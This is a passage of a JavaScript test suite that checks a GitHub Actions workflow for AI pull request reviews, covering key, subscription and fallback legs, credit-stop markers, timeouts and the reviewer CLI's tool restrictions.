  assert.deepEqual(s.with, {
    "pr-number": `\${{ inputs.pr-number }}`,
    "head-sha": `\${{ inputs.head-sha }}`,
    "base-sha": `\${{ inputs.base-sha }}`,
    "event-action": `\${{ inputs.event-action }}`,
  });
  for (const name of ["proceed", "state", "draft", "head-repo", "author"]) {
    assert.equal(
      read.outputs[name],
      `\${{ steps.read.outputs.${name} }}`,
      name,
    );
  }
});

// GitHub skips a job whose need was skipped unless its if names a status
// function; the expression tests above stub cancelled(), so this pins it.
test("every job that needs the resolve-pull-request job opens its gate with a status function", () => {
  const dependents = Object.entries(workflow.jobs).filter(([, job]) =>
    [job.needs].flat().includes("resolve-pull-request"),
  );
  assert.deepEqual(dependents.map(([name]) => name).sort(), [
    "check-key-credit",
    "publish-review",
    "review-fallback",
    "review-key",
    "review-subscription",
  ]);
  for (const [name, job] of dependents) {
    assert.match(String(job.if), /!cancelled\(\)|always\(\)/u, name);
  }
});

test("each pull request value reads the resolve-pull-request job's output with pr-number, else the event", () => {
  const event = {
    number: 9,
    "head-sha": "c".repeat(40),
    "base-sha": "d".repeat(40),
    "base-ref": "trunk",
    "head-ref": "topic",
    action: "opened",
  };
  const pr = withPr((g) => {
    g.event.action = event.action;
    Object.assign(g.event.pull_request, {
      number: event.number,
      head: {
        ...g.event.pull_request.head,
        sha: event["head-sha"],
        ref: event["head-ref"],
      },
      base: { sha: event["base-sha"], ref: event["base-ref"] },
    });
  });
  let seen = 0;
  for (const [name, job] of Object.entries(workflow.jobs)) {
    for (const s of job.steps) {
      for (const value of [
        ...Object.values(s.env ?? {}),
        ...Object.values(s.with ?? {}),
      ]) {
        const expressions = [
          ...String(value).matchAll(
            /\$\{\{([^}]*needs\.resolve-pull-request\.outputs\.([\w-]+)[^}]*)\}\}/gu,
          ),
        ];
        if (expressions.length === 0) continue;
        assert.equal(expressions.length, 1, `${name} / ${s.name}`);
        const [, expression, field] = expressions[0];
        assert.ok(field in event, `${name} / ${s.name}: ${field}`);
        const at = (github, inputs) =>
          String(
            evaluate(expression, {
              github,
              inputs,
              needs: { "resolve-pull-request": { outputs: READ } },
            }),
          );
        assert.equal(at(pr, {}), String(event[field]), `${name} / ${s.name}`);
        assert.equal(at(WR, WR_INPUTS), READ[field], `${name} / ${s.name}`);
        seen += 1;
      }
    }
  }
  // Each leg read the event 17 times (checkout, scope 4, full diff 2,
  // context, settled threads 4, prior findings 2, compose 2, handoff
  // upload); the status job 8 (download, hold note, publish 3, hold 3).
  assert.equal(seen, 3 * 19 + 8);
});

test("the subscription job starts only on an exact handoff, a key job with no key or a credit skip", () => {
  // The check-key-credit job's start call names the first leg; the key job's
  // last step names the next one.
  const starts = (keyOutputs, result = "success", skipKey = false) =>
    Boolean(
      evaluate(subscription.if, {
        github: PR,
        inputs: { "allowed-bot-sender-ids": "" },
        needs: {
          "check-key-credit": { outputs: select.start({ skipKey }) },
          "review-key": { result, outputs: keyOutputs },
        },
      }),
    );
  // A key job skipped by the credit read, and no other skip.
  assert.equal(starts({}, "skipped", true), true);
  assert.equal(starts({}, "skipped", false), false);
  // A key job that failed or was cancelled starts nothing, as before: its
  // next-leg step is its last and has no if:, so it never ran.
  assert.equal(key.steps.at(-2).id, "next");
  assert.equal(key.steps.at(-2).if, undefined);
  for (const result of ["failure", "cancelled"]) {
    assert.equal(starts({}, result), false, result);
  }
  assert.deepEqual(subscription.needs, [
    "check-kill-switch",
    "resolve-pull-request",
    "check-key-credit",
    "review-key",
  ]);
  const credit = { handoff: "true", "handoff-reason": "credit-stop" };
  assert.equal(starts(handedOn("key", {}, credit)), true);
  assert.equal(
    starts(handedOn("key", {}, { ...credit, "handoff-reason": "auth" })),
    true,
  );
  assert.equal(starts(handedOn("key", { credentialSet: "false" })), true);
  for (const handoff of ["", "false", "True", "true ", "1"]) {
    assert.equal(
      starts(handedOn("key", {}, { ...credit, handoff })),
      false,
      JSON.stringify(handoff),
    );
  }
  // A key leg that never decided (the scope step skipped the review) hands
  // on nothing.
  assert.equal(starts(select.next({ state: "" })), false);
  assert.doesNotMatch(subscription.if, /always\(\)|failure\(\)/u);
});

test("the key job runs unless the start call names the subscription leg, a failed check-key-credit included", () => {
  const runs = (outputs, result = "success") =>
    Boolean(
      evaluate(key.if, {
        github: PR,
        inputs: { "allowed-bot-sender-ids": "" },
        needs: {
          "check-key-credit": { result, outputs },
        },
      }),
    );
  assert.equal(runs(select.start({ skipKey: true })), false);
  assert.equal(runs(select.start({ skipKey: false })), true);
  // A failed start call leaves next-leg empty: the key runs. A skipped one
  // past the shared gate is key-off: the key does not run.
  assert.equal(runs({}, "failure"), true);
  assert.equal(runs({}, "skipped"), false);
  assert.deepEqual(key.needs, [
    "check-kill-switch",
    "resolve-pull-request",
    "check-key-credit",
  ]);
  const gate = workflow.jobs["check-key-credit"];
  assert.deepEqual(gate.permissions, { actions: "read" });
  const gateStep = step(gate, "gate");
  assert.equal(gateStep.uses, "$/.github/actions/select-model-credential");
  assert.equal(gateStep.with.leg, "start");
  // The caller's window and reset time reach the gate as inputs, never inline.
  assert.equal(
    gateStep.with["window-hours"],
    `\${{ inputs.key-credit-window-hours }}`,
  );
  assert.equal(gateStep.with["reset-at"], `\${{ inputs.key-credit-reset-at }}`);
  assert.equal(gate.outputs["next-leg"], `\${{ steps.gate.outputs.next-leg }}`);
  assert.doesNotMatch(JSON.stringify(gate), /secrets\./u);
});

test("every job routes through the governed runner input and installs pinned Node on self-hosted runners before invoking node", () => {
  const runnerInput = workflow.on.workflow_call.inputs.runner;
  assert.equal(runnerInput.type, "string");
  assert.equal(runnerInput.default, "ubuntu-24.04");
  for (const [name, job] of Object.entries(workflow.jobs)) {
    assert.equal(job["runs-on"], `\${{ inputs.runner }}`, name);
  }
  for (const name of [
    "check-kill-switch",
    "check-key-credit",
    "review-key",
    "review-subscription",
    "review-fallback",
    "publish-review",
  ]) {
    const first = workflow.jobs[name].steps[0];
    assert.equal(first.uses, "$/.github/actions/setup-pinned-node", name);
    assert.equal(first.if, "runner.environment == 'self-hosted'", name);
  }
  const setupActionDir = path.join(
    __dirname,
    "..",
    "actions",
    "setup-pinned-node",
  );
  const setupAction = fs.readFileSync(
    path.join(setupActionDir, "action.yml"),
    "utf8",
  );
  const fallbackMatch = setupAction.match(
    /VERSION_FILE:-\$GITHUB_ACTION_PATH\/([^\s}"]+)/u,
  );
  assert.ok(fallbackMatch, "setup-pinned-node default path must be declared");
  const resolvedPin = path.resolve(setupActionDir, fallbackMatch[1]);
  assert.match(
    fs.readFileSync(resolvedPin, "utf8").trim(),
    /^[0-9]+\.[0-9]+\.[0-9]+$/u,
  );
});

const KEY_OFF = [
  { CLAUDE_API_KEYS_DISABLED: "true" },
  { REVIEWS_KEY_EXHAUSTED: "true" },
  { CLAUDE_API_KEYS_DISABLED: "true", REVIEWS_KEY_EXHAUSTED: "true" },
];
const KEY_ON = [
  {},
  { CLAUDE_API_KEYS_DISABLED: "false", REVIEWS_KEY_EXHAUSTED: "false" },
  { CLAUDE_API_KEYS_DISABLED: "", REVIEWS_KEY_EXHAUSTED: "" },
];

// One run's leg jobs from the caller's variables: check-key-credit's gate
// decides whether it ran, and each later job reads that result as the runner
// would hand it on.
function legRun(
  vars,
  { github = PR, inputs = {}, kill, start, keyOutputs, subOutputs } = {},
) {
  const context = (needs) => ({
    github,
    inputs: { "allowed-bot-sender-ids": "", ...inputs },
    vars,
    needs: {
      "check-kill-switch": kill ?? { result: "skipped", outputs: {} },
      ...needs,
    },
  });
  const gateRan = Boolean(
    evaluate(workflow.jobs["check-key-credit"].if, context({})),
  );
  const credit = gateRan
    ? { result: "success", outputs: start ?? select.start({ skipKey: false }) }
    : { result: "skipped", outputs: {} };
  const keyRan = Boolean(
    evaluate(key.if, context({ "check-key-credit": credit })),
  );
  const keyJob = keyRan
    ? { result: "success", outputs: keyOutputs ?? {} }
    : { result: "skipped", outputs: {} };
  const legNeeds = { "check-key-credit": credit, "review-key": keyJob };
  const subRan = Boolean(evaluate(subscription.if, context(legNeeds)));
  const reason = subRan
    ? decide("subscription", {
        reason: evaluate(
          step(subscription, "credential").with.reason,
          context(legNeeds),
        ),
      }).outputs["fallback-reason"]
    : "";
  const subJob = subRan
    ? {
        result: "success",
        outputs: subOutputs ?? { "scope-review": "sub", "pr-files": "s" },
      }
    : { result: "skipped", outputs: {} };
  const allNeeds = { ...legNeeds, "review-subscription": subJob };
  return {
    gateRan,
    keyRan,
    subRan,
    reason,
    fallbackRan: Boolean(evaluate(fallback.if, context(allNeeds))),
    publishRan: Boolean(evaluate(status.if, { needs: allNeeds })),
    publishEnv: (name, v) =>
      evaluate(status.steps.find((s) => s.name === name).env[v], {
        needs: allNeeds,
      }),
  };
}

test("key-off skips check-key-credit and the key job, and the subscription job reviews for no-key", () => {
  for (const vars of KEY_OFF) {
    const name = JSON.stringify(vars);
    const run = legRun(vars);
    assert.equal(run.gateRan, false, `check-key-credit runs under ${name}`);
    assert.equal(run.keyRan, false, `review-key runs under ${name}`);
    assert.equal(
      run.subRan,
      true,
      `review-subscription is skipped under ${name}`,
    );
    assert.equal(
      run.reason,
      "no-key",
      `subscription fallback-reason under ${name}`,
    );
    assert.equal(
      run.publishRan,
      true,
      `publish-review is skipped under ${name}`,
    );
    for (const stepName of ["Publish the review", "Apply the hold"]) {
      assert.equal(
        run.publishEnv(stepName, "PR_FILES"),
        "s",
        `${stepName} PR_FILES under ${name}`,
      );
    }
    assert.equal(
      run.publishEnv("Publish the review", "SCOPE_REVIEW"),
      "sub",
      name,
    );
    assert.equal(
      run.fallbackRan,
      false,
      `review-fallback runs with no handoff under ${name}`,
    );
    const handedOff = legRun(vars, {
      subOutputs: { handoff: "true", "next-leg": "fallback" },
    });
    assert.equal(
      handedOff.fallbackRan,
      true,
      `review-fallback skips a handoff under ${name}`,
    );
    // key-off opens no gate the subscription job keeps.
    const fork = withPr((g) => {
      g.event.pull_request.head.repo.full_name = "fork/r";
    });
    assert.equal(
      legRun(vars, { github: fork }).subRan,
      false,
      `a fork reaches review-subscription under ${name}`,
    );
    const stopped = legRun(vars, {
      inputs: { "kill-switch": true },
      kill: { result: "success", outputs: { proceed: "false" } },
    });
    assert.equal(
      stopped.subRan,
      false,
      `a kill switch stop reaches review-subscription under ${name}`,
    );
  }
});

test("with the key on, check-key-credit and the key job run and the subscription job follows only a handoff or a credit skip", () => {
  for (const vars of KEY_ON) {
    const name = JSON.stringify(vars);
    const run = legRun(vars);
    assert.equal(
      run.gateRan,
      true,
      `check-key-credit is skipped under ${name}`,
    );
    assert.equal(run.keyRan, true, `review-key is skipped under ${name}`);
    assert.equal(
      run.subRan,
      false,
      `review-subscription runs with no handoff under ${name}`,
    );
    const handoff = legRun(vars, {
      keyOutputs: handedOn(
        "key",
        {},
        { handoff: "true", "handoff-reason": "credit-stop" },
      ),
    });
    assert.deepEqual(
      [handoff.keyRan, handoff.subRan, handoff.reason],
      [true, true, "credit-stop"],
      `key handoff under ${name}`,
    );
    const skipped = legRun(vars, { start: select.start({ skipKey: true }) });
    assert.deepEqual(
      [skipped.gateRan, skipped.keyRan, skipped.subRan, skipped.reason],
      [true, false, true, "credit-stop"],
      `credit skip under ${name}`,
    );
    const failed = legRun(vars, { start: {} });
    assert.equal(
      failed.keyRan,
      true,
      `a start call with no next-leg skips the key under ${name}`,
    );
  }
});

test("check-key-credit's gate is the key and subscription jobs' gate plus key-off, the only job gate that reads it", () => {
  const flat = (text) => text.replace(/\s+/gu, " ").trim();
  const keyOffClause =
    "&& !(vars.CLAUDE_API_KEYS_DISABLED == 'true' || vars.REVIEWS_KEY_EXHAUSTED == 'true') ";
  const gateIf = flat(workflow.jobs["check-key-credit"].if);
  assert.equal(
    gateIf.split(keyOffClause).length,
    2,
    "check-key-credit names key-off once",
  );
  const shared = gateIf.replace(keyOffClause, "");
  assert.equal(
    flat(key.if),
    `needs.check-key-credit.result != 'skipped' && needs.check-key-credit.outputs.next-leg != 'subscription' && ${shared}`,
  );
  assert.equal(
    flat(subscription.if),
    `(needs.review-key.outputs.next-leg == 'subscription' || needs.check-key-credit.outputs.next-leg == 'subscription' || needs.check-key-credit.result == 'skipped') && ${shared}`,
  );
  for (const [id, job] of Object.entries(workflow.jobs)) {
    if (id === "check-key-credit" || id === "check-kill-switch") continue;
    assert.doesNotMatch(String(job.if ?? ""), /vars\./u, id);
  }
});

test("only the key job uploads the gate's marker, only after a credit stop, kept 7 days", () => {
  const marker = step(key, "credit-marker");
  const upload = key.steps.find(
    (s) => s.name === "Upload the key's credit-stop marker",
  );
  const context = (
    laneClass,
    name = "key-credit-stop-w.yml-claude-review-key",
  ) => ({
    needs: { "check-key-credit": { outputs: { marker: name } } },
    steps: {
      claude: { outputs: { "lane-class": laneClass } },
      chunks: { outputs: { "lane-class": "" } },
    },
  });
  const writes = (...args) => Boolean(evaluate(marker.if, context(...args)));
  assert.equal(writes("credit-stop"), true);
  for (const laneClass of ["auth", "rate-limit", "", "other"]) {
    assert.equal(writes(laneClass), false, laneClass);
  }
  // An unreadable gate names no marker, so nothing uploads.
  assert.equal(writes("credit-stop", ""), false);
  // A later chunk's credit stop records too.
  assert.equal(
    Boolean(
      evaluate(marker.if, {
        ...context(""),
        steps: { chunks: { outputs: { "lane-class": "credit-stop" } } },
      }),
    ),
    true,
  );
  assert.match(
    marker.run,
    /"\$GITHUB_RUN_ID" >"\$RUNNER_TEMP\/key-credit-stop\/run-id"$/mu,
  );
  assert.match(upload.uses, /^actions\/upload-artifact@[0-9a-f]{40}$/u);
  assert.equal(
    upload.if,
    "always() && steps.credit-marker.outcome == 'success' && steps.credit-marker-scan.outputs.clean == 'true'",
  );
  assert.equal(
    upload.with.name,
    `\${{ needs.check-key-credit.outputs.marker }}`,
  );
  assert.equal(upload.with.path, `\${{ runner.temp }}/key-credit-stop/run-id`);
  assert.equal(upload.with["retention-days"], 7);
  assert.equal(upload["continue-on-error"], true);
  // The gate hands the marker name on and writes no credit-stop marker of
  // its own: the window counts from the key job's upload.
  const gate = workflow.jobs["check-key-credit"];
  assert.equal(gate.outputs.marker, `\${{ steps.gate.outputs.marker }}`);
  for (const job of Object.values(workflow.jobs)) {
    assert.equal(
      job.steps.some((s) =>
        /credit stop in run|credit-stop marker/u.test(s.name),
      ),
      job === key,
      job.name,
    );
  }
});

test("the gate job uploads the probing marker it names, right after the read, kept 7 days", () => {
  const gate = workflow.jobs["check-key-credit"];
  assert.deepEqual(
    gate.steps.map((s) => s.name),
    [
      "Set up Node",
      "Read the key's credit history",
      "Write the key's probing marker",
      "Scan the key's probing marker for credentials",
      "Upload the key's probing marker",
      "Log the API budget",
    ],
  );
  const write = step(gate, "probe-marker");
  const writes = (name) =>
    Boolean(
      evaluate(write.if, {
        steps: { gate: { outputs: { "probing-marker": name } } },
      }),
    );
  assert.equal(writes("key-credit-probing-w.yml-claude-review-key"), true);
  assert.equal(writes(""), false);
  assert.match(
    write.run,
    /"\$GITHUB_RUN_ID" >"\$RUNNER_TEMP\/key-credit-probing\/run-id"$/mu,
  );
  const upload = gate.steps.find(
    (s) => s.name === "Upload the key's probing marker",
  );
  assert.match(upload.uses, /^actions\/upload-artifact@[0-9a-f]{40}$/u);
  assert.equal(
    upload.if,
    "always() && steps.probe-marker.outcome == 'success' && steps.probe-marker-scan.outputs.clean == 'true'",
  );
  assert.equal(upload.with.name, `\${{ steps.gate.outputs.probing-marker }}`);
  assert.equal(
    upload.with.path,
    `\${{ runner.temp }}/key-credit-probing/run-id`,
  );
  assert.equal(upload.with["retention-days"], 7);
  assert.equal(upload["continue-on-error"], true);
  // An artifact upload uses the runner's token, not the job token, so the
  // gate keeps actions: read and nothing more.
  assert.deepEqual(gate.permissions, { actions: "read" });
});

test("after a credit skip the status job runs and reads the subscription job's scope", () => {
  const needs = (keyResult, subResult) => ({
    "review-key": {
      result: keyResult,
      outputs:
        keyResult === "skipped"
          ? {}
          : { "scope-review": "key", "pr-files": "k" },
    },
    "review-subscription": {
      result: subResult,
      outputs:
        subResult === "skipped"
          ? {}
          : { "scope-review": "sub", "pr-files": "s" },
    },
  });
  const runs = (k, s) => Boolean(evaluate(status.if, { needs: needs(k, s) }));
  assert.equal(runs("skipped", "success"), true);
  assert.equal(runs("success", "skipped"), true);
  assert.equal(runs("skipped", "skipped"), false);
  for (const name of ["Publish the review", "Apply the hold"]) {
    const env = status.steps.find((s) => s.name === name).env;
    const read = (k, s, v) => evaluate(env[v], { needs: needs(k, s) });
    assert.equal(read("skipped", "success", "PR_FILES"), "s", name);
    assert.equal(read("success", "success", "PR_FILES"), "k", name);
    assert.equal(read("success", "skipped", "PR_FILES"), "k", name);
  }
  const publish = status.steps.find((s) => s.name === "Publish the review").env;
  for (const v of [
    "SCOPE_REVIEW",
    "SKIP",
    "SKIP_REASON",
    "SINCE",
    "SCOPE",
    "MARKER_ID",
    "MERGE_BASE",
  ]) {
    assert.match(
      publish[v],
      /needs\.review-key\.result == 'skipped' && needs\.review-subscription\.outputs\./u,
      v,
    );
  }
  assert.equal(
    evaluate(publish.SCOPE_REVIEW, { needs: needs("skipped", "success") }),
    "sub",
  );
  // The subscription leg records the skip as the credit stop it follows: the
  // start call's next-reason, the key job having left none.
  const previous = evaluate(step(subscription, "credential").with.reason, {
    needs: {
      "review-key": { result: "skipped", outputs: {} },
      "check-key-credit": { outputs: select.start({ skipKey: true }) },
    },
  });
  assert.equal(
    decide("subscription", { reason: previous }).outputs["fallback-reason"],
    "credit-stop",
  );
  assert.equal(
    step(subscription, "review-outcome").with["fallback-reason"],
    LEG_REASON,
  );
});

test("the status job takes the last summary from the subscription leg when the key leg left none", async () => {
  const dir = makeTemporaryDirectory("pr-review-cli-handoffs-");
  const write = (leg, data) => {
    const bytes = Buffer.from(JSON.stringify(data));
    fs.writeFileSync(path.join(dir, `${leg}.json`), bytes);
    return crypto.createHash("sha256").update(bytes).digest("hex");
  };
  const check = status.steps.find((s) => s.id === "handoffs");
  const run = async (env) => {
    const outputs = {};
    const core = {
      setOutput: (k, v) => {
        outputs[k] = v;
      },
      warning: () => {},
    };
    await runScript(
      check.with.script,
      { HANDOFF_DIR: dir, KEY_SHA256: "", SUB_SHA256: "", ...env },
      { require, core },
    );
    return outputs;
  };
  const sub = write("review-subscription", { "last-summary": "from sub" });
  assert.equal((await run({ SUB_SHA256: sub }))["last-summary"], "from sub");
  const keyLeg = write("review-key", { "last-summary": "from key" });
  assert.equal(
    (await run({ KEY_SHA256: keyLeg, SUB_SHA256: sub }))["last-summary"],
    "from key",
  );
});

test("the subscription job repeats the key job's steps but for the credential and the fallback reason", () => {
  // The credential step differs only in its leg, its secret, and the inputs
  // only one of the two legs takes (key-off on the key leg, the previous
  // leg's reason on the subscription leg).
  // The standards step differs only in its ref: a later leg reuses the
  // commit the key leg resolved, so the run reads one standards commit.
  const strip = (steps, leg, secret, input, standardsRef) =>
    steps.map((s) => {
      const copy = structuredClone(s);
      if (copy.id === "standards") {
        assert.equal(copy.with.ref, standardsRef);
        delete copy.with.ref;
      }
      if (copy.id === "credential") {
        assert.equal(copy.with.leg, leg);
        assert.equal(
          copy.with["credential-set"],
          `\${{ secrets.${secret} != '' }}`,
        );
        for (const name of ["leg", "credential-set", "key-off", "reason"]) {
          delete copy.with[name];
        }
      }
      if (copy.id === "claude" || copy.id === "chunks") {
        assert.equal(copy.with[input], `\${{ secrets.${secret} }}`);
        delete copy.with[input];
      }
      if (copy.id === "review-outcome") delete copy.with["fallback-reason"];
      return copy;
    });
  assert.equal(
    step(key, "credential").with["key-off"],
    `\${{ vars.CLAUDE_API_KEYS_DISABLED == 'true' || vars.REVIEWS_KEY_EXHAUSTED == 'true' }}`,
  );
  assert.equal(step(key, "credential").with.reason, undefined);
  assert.equal(step(subscription, "credential").with["key-off"], undefined);
  // Only the key leg's credit stop says the key is out, so only it uploads
  // the gate's marker.
  const keyOnly = new Set([
    "Write the key's credit-stop marker",
    "Scan the key's credit-stop marker for credentials",
    "Upload the key's credit-stop marker",
  ]);
  assert.deepEqual(
    strip(
      subscription.steps,
      "subscription",
      "CLAUDE_CODE_OAUTH_TOKEN",
      "subscription-token",
      `\${{ needs.review-key.outputs.standards-sha || 'main' }}`,
    ),
    strip(
      key.steps.filter((s) => !keyOnly.has(s.name)),
      "key",
      "CLAUDE_API_KEY",
      "api-key",
      "main",
    ),
  );
  for (const field of [
    "permissions",
    "outputs",
    "timeout-minutes",
    "cache-mode",
  ]) {
    assert.deepEqual(subscription[field], key[field], field);
  }
  for (const s of subscription.steps) {
    assert.doesNotMatch(s.uses ?? "", /download-artifact|actions\/cache/u);
    assert.doesNotMatch(s.run ?? "", /needs\./u, s.name);
    assert.doesNotMatch(s.with?.script ?? "", /needs\./u, s.name);
  }
  const names = key.steps.map((s) => s.name);
  assert.ok(
    names.indexOf("Apply the Claude managed settings") <
      names.indexOf("Isolate the runner") &&
      names.indexOf("Isolate the runner") < names.indexOf("Check out"),
  );
});

test("a leg whose runner isolation failed reports install-failed, not no-outcome", () => {
  const { judge } = require("../actions/publish-review/publish.cjs");
  for (const [name, job, prefix] of [
    ["review-key", key, "KEY"],
    ["review-subscription", subscription, "SUB"],
    ["review-fallback", fallback, "SUB"],
  ]) {
    assert.ok(step(job, "isolate"), `${name} has an isolate step`);
    // The isolate step stops the job, so no later step ran or set an output.
    const leg = (isolate, outcomeClass = "") => {
      const context = {
        steps: {
          isolate: { outcome: isolate },
          claude: { outputs: {} },
          "review-outcome": { outputs: { "failure-class": outcomeClass } },
        },
      };
      const out = (field) =>
        String(evaluate(job.outputs[field], context) ?? "");
      return { FAILED: out("review-failed"), CLASS: out("failure-class") };
    };
    for (const outcome of ["failure", "cancelled"]) {
      const { FAILED, CLASS } = leg(outcome);
      assert.equal(CLASS, "install-failed", `${name} ${outcome}`);
      const env =
        prefix === "KEY"
          ? { KEY_FAILED: FAILED, KEY_CLASS: CLASS }
          : { SUB_RESULT: "failure", SUB_FAILED: FAILED, SUB_CLASS: CLASS };
      assert.equal(
        judge(env).failureClass,
        "install-failed",
        `${name} ${outcome}`,
      );
    }
    assert.equal(leg("success").CLASS, "", `${name} success`);
    assert.equal(
      leg("failure", "timeout").CLASS,
      "timeout",
      `${name} reported class`,
    );
  }
});

test("the key job runs no model when the key is empty or REVIEWS_KEY_EXHAUSTED or CLAUDE_API_KEYS_DISABLED is true", () => {
  // The step's inputs as the runner hands them to the action: strings.
  const present = (job, leg, secrets, exhausted, disabled) => {
    const inputs = step(job, "credential").with;
    const context = {
      secrets,
      vars: {
        REVIEWS_KEY_EXHAUSTED: exhausted,
        CLAUDE_API_KEYS_DISABLED: disabled,
      },
    };
    return decide(leg, {
      credentialSet: String(evaluate(inputs["credential-set"], context)),
      keyOff:
        inputs["key-off"] === undefined
          ? ""
          : String(evaluate(inputs["key-off"], context) ?? ""),
    }).outputs.present;
  };
  const keyPresent = (secret, exhausted, disabled) =>
    present(key, "key", { CLAUDE_API_KEY: secret }, exhausted, disabled);
  assert.equal(keyPresent("k", ""), "true");
  // The org switch holds every key off; unset or false keeps the key.
  assert.equal(keyPresent("k", "", "true"), "false");
  assert.equal(keyPresent("k", undefined, "false"), "true");
  assert.equal(keyPresent("k", "true", "false"), "false");
  assert.equal(keyPresent("k", undefined), "true");
  assert.equal(keyPresent("k", "false"), "true");
  assert.equal(keyPresent("k", "true"), "false");
  assert.equal(keyPresent("", ""), "false");
  assert.equal(
    present(
      subscription,
      "subscription",
      { CLAUDE_CODE_OAUTH_TOKEN: "t" },
      "true",
    ),
    "true",
  );
  // The reason the subscription leg records, from the key job's next-reason.
  const reason = (flags, launcher) =>
    decide("subscription", {
      reason: handedOn("key", flags, launcher)["next-reason"],
    }).outputs["fallback-reason"];
  assert.equal(
    reason({}, { handoff: "true", "handoff-reason": "credit-stop" }),
    "credit-stop",
  );
  assert.equal(
    reason({}, { handoff: "true", "handoff-reason": "auth" }),
    "auth",
  );
  assert.equal(reason({ credentialSet: "false" }), "no-key");
  assert.equal(reason({ keyOff: "true" }), "no-key");
});

const minutes = (value, lane) =>
  Number(evaluate(String(value), { inputs: { lane } }));

// Whether a step continues on error, evaluated as the runner does. After a
// composite action (`uses: $/...`) runs, the runner replaces the step's
// `inputs` and `steps` contexts with the action's own before it reads
// continue-on-error (actions/runner CompositeActionHandler.cs), so there
// only the step's env still carries the workflow's publish input.
function continues(s, publish) {
  const value = s["continue-on-error"];
  if (value === undefined || typeof value === "boolean") return value === true;
  // Only env values the publish input sets matter here.
  const env = Object.fromEntries(
    Object.entries(s.env ?? {})
      .filter(([, text]) => /^\$\{\{\s*inputs\.publish\s*\}\}$/u.test(text))
      .map(([name]) => [name, publish]),
  );
  const composite = String(s.uses ?? "").startsWith("$/");
  return (
    evaluate(String(value), {
      inputs: composite ? {} : { publish },
      steps: composite ? {} : undefined,
      env,
    }) === true
  );
}

// GitHub compares strings ignoring case, so `Comments` is comments mode.
for (const publish of ["summary", "", "anything"]) {
  test(`publish=${JSON.stringify(publish)} continues every step on error and keeps every job inside its limit`, () => {
    for (const job of Object.values(workflow.jobs)) {
      for (const s of job.steps) {
        assert.equal(continues(s, publish), true, `${job.name} / ${s.name}`);
      }
      for (const lane of ["code", "security"]) {
        const total = job.steps.reduce((sum, s) => {
          assert.ok(
            s["timeout-minutes"] !== undefined,
            `${job.name} / ${s.name} has no timeout`,
          );
          return sum + minutes(s["timeout-minutes"], lane);
        }, 0);
        // Job setup and post steps (action downloads, the artifact post
        // step) count against the job's limit too, so it keeps headroom.
        assert.ok(
          total + 5 <= minutes(job["timeout-minutes"], lane),
          `${job.name} (${lane}): steps ${total} min`,
        );
      }
    }
  });
}

// The header's contract: in comments mode the status job goes red, naming the
// class, when no review happened; publish.cjs fails the step for it.
test("comments mode lets the hardening, publish and hold steps fail the job", () => {
  const job = key;
  for (const name of [
    "Apply the Claude managed settings",
    "Isolate the runner",
    "Check out",
  ]) {
    const s = job.steps.find((x) => x.name === name);
    assert.equal(continues(s, "comments"), false, `${job.name} / ${name}`);
  }
  for (const name of ["Publish the review", "Apply the hold"]) {
    const s = status.steps.find((x) => x.name === name);
    assert.equal(continues(s, "comments"), false, name);
  }
});

test("the shadow report uploads per lane and attempt, overwriting on a rerun", () => {
  const upload = status.steps.find(
    (s) => s.name === "Upload the shadow report",
  );
  assert.equal(
    upload.with.name,
    `pr-review-cli-\${{ inputs.lane }}-\${{ github.run_attempt }}`,
  );
  assert.equal(upload.with.overwrite, true);
  assert.equal(upload.with["if-no-files-found"], "ignore");
  assert.equal(
    Boolean(evaluate(upload.if, { inputs: { publish: "comments" } })),
    false,
  );
});

test("shadow lane records carry their own lane id", () => {
  const laneId = (lane, publish) =>
    evaluate(step(key, "review-outcome").with["lane-id"], {
      inputs: { lane, publish },
    });
  assert.equal(laneId("code", "comments"), "pr-review");
  assert.equal(laneId("security", "comments"), "pr-review-security");
  assert.equal(laneId("code", "summary"), "pr-review-shadow");
  assert.equal(laneId("security", "summary"), "pr-review-security-shadow");
});

test("run-claude-cli accepts the launcher step's inputs for both lanes and passes the tool rules through", () => {
  const workspace = makeTemporaryDirectory("pr-review-cli-launch-");
  fs.mkdirSync(path.join(workspace, ".lane", "plugins", "review"), {
    recursive: true,
  });
  const prompt = path.join(workspace, "prompt.md");
  const schema = path.join(workspace, "schema.json");
  fs.writeFileSync(prompt, "Review.\n");
  fs.writeFileSync(schema, "{}");
  const launcher = step(key, "claude");
  // run-claude-cli's action.yml maps each input to LANE_<INPUT>.
  const variable = (input) =>
    `LANE_${input.toUpperCase().replaceAll("-", "_")}`;
  for (const [lane, skill] of [
    ["code", "review:code-review"],
    ["security", "review:security-review"],
  ]) {
    const contexts = {
      inputs: { lane, role: "reviews" },
      secrets: { CLAUDE_API_KEY: "key-value-for-tests-1234" },
      steps: {
        compose: {
          outputs: {
            "prompt-file": prompt,
            "schema-file": schema,
            skill,
            model: "sonnet",
            effort: "high",
            "max-turns": "75",
          },
        },
      },
    };
    const resolve = (value) =>
      String(value).replace(/\$\{\{([\s\S]*?)\}\}/gu, (_, expression) =>
        String(evaluate(expression, contexts) ?? ""),
      );
    const env = {
      GITHUB_WORKSPACE: workspace,
      LANE_CLI_VERSION: "2.1.302",
      LANE_CLI_PATH: "/usr/bin/claude",
      LANE_WORK_DIR: workspace,
      LANE_WATCHDOG_MAX_WAIT_MS: "1800000",
      LANE_SUBSCRIPTION_TOKEN: "",
    };
    for (const [input, value] of Object.entries(launcher.with)) {
      // cli-version feeds the install step; the run step gets the installed one.
      if (input === "cli-version") continue;
      env[input === "lane" ? "LANE_NAME" : variable(input)] = resolve(value);
    }
    const config = readConfig(env);
    const args = cliArgs(config);
    assert.equal(
      config.lane,
      lane === "code" ? "pr-review" : "pr-review-security",
    );
    assert.deepEqual(config.allowedTools, [
      "Read",
      "Grep",
      "Glob",
      `Skill(${skill})`,
      "Agent",
    ]);
    assert.deepEqual(config.tools, ["Read", "Grep", "Glob", "Skill", "Agent"]);
    assert.equal(config.legTimeoutMs, (lane === "code" ? 11 : 13) * 60_000);
    assert.deepEqual(args.slice(args.indexOf("--allowedTools")), [
      "--allowedTools",
      "Read",
      "Grep",
      "Glob",
      `Skill(${skill})`,
      "Agent",
    ]);
    assert.ok(args.includes("--disallowedTools"));
    assert.ok(
      args
        .slice(
          args.indexOf("--disallowedTools") + 1,
          args.indexOf("--allowedTools"),
        )
        .includes("mcp__*"),
      "disallow-mcp default appends mcp__* to --disallowedTools",
    );
    assert.deepEqual(
      args.flatMap((a, i) => (a === "--plugin-dir" ? [args[i + 1]] : [])),
      [path.join(workspace, ".lane", "plugins", "review")],
      "exactly one --plugin-dir, the staged review plugin",
    );
    assert.equal(args[args.indexOf("--permission-prompts") + 1], "none");
  }
});

